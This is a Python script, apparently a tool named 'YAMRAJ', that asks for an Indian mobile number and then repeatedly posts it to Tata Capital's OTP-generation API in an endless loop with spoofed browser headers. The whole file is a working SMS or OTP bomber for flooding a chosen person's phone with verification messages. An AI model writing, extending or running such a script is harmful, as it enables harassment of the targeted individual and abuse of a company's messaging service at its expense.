import requests
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from colorama import Fore

RED = Fore.RED
GREEN = Fore.GREEN
CYAN = Fore.CYAN
YELLOW = Fore.YELLOW
Y = Fore.YELLOW
C = Fore.CYAN
G = Fore.GREEN

def check_connection():
    try:
         requests.get("https://www.namecheap.com/visual/font-generator/checkmarks/")
         pass
    except:
        print(f"{RED}[-] {CYAN}No Internet connection !")
        sys.exit(0)
check_connection()

#ascii art
print(f"""
{RED}
██  ██ ▄████▄ ██▄  ▄██ █████▄  ▄████▄    ██
 ▀██▀  ██▄▄██ ██ ▀▀ ██ ██▄▄██▄ ██▄▄██    ██
  ██   ██  ██ ██    ██ ██   ██ ██  ██ ████▀
{CYAN}──────────────────────────────────────────
{GREEN}                v0.0.2
""")
print(f"""{C}
+----------------------------------+
| {Y}Author    : {G}Basantt{C}               |
| {Y}Instagram : {G}baysawnt{C}         |
+----------------------------------+
""")

target = input(f"{RED}[-] {CYAN}Enter a number without (+91) {Y}:{G}")


def tatacar(target):
    url = "https://hlonline.tatacapital.com/APILayer/dlp/otp/services/generateOtp"

    headers = {
        "Host": "hlonline.tatacapital.com",
        "Content-Length": "156",
        "Sec-Ch-Ua-Platform": "\"Linux\"",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept": "application/json, text/plain, */*",
        "Sec-Ch-Ua": "\"Not?A_Brand\";v=\"99\", \"Chromium\";v=\"130\"",
        "Content-Type": "application/json",
        "Sec-Ch-Ua-Mobile": "?0",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36",
        "Origin": "https://www.tatacapital.com",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.tatacapital.com/",
        "Accept-Encoding": "gzip, deflate, br",
        "Priority": "u=1, i",
    }

    data = {
        "mobileNumber": target,
        "isNew": 1,
        "deviceOs": "web",
        "sourceName": "Bing_Search",
        "subSourceName": None,
        "webOsCapture": "Linux x86_64",
        "deviceCapture": "Web"
    }

    try:
        response = requests.post(url, headers=headers, json=data)
        print(f"{GREEN}[✔] {CYAN}otp sent")
    except:
        print(f"{RED}[✗] {CYAN}Error!")
        
# tatacar(target)
def main():
    tp = ThreadPoolExecutor(max_workers=5)
    stopped = False
    try:
        while True:
            tp.submit(tatacar, target)
            time.sleep(5)

    except KeyboardInterrupt:
        if not stopped:
            stopped = True
            print("Stopping...")
            tp.shutdown(wait=False, cancel_futures=True)
            sys.exit(0)

if __name__ == "__main__":
    main()
    
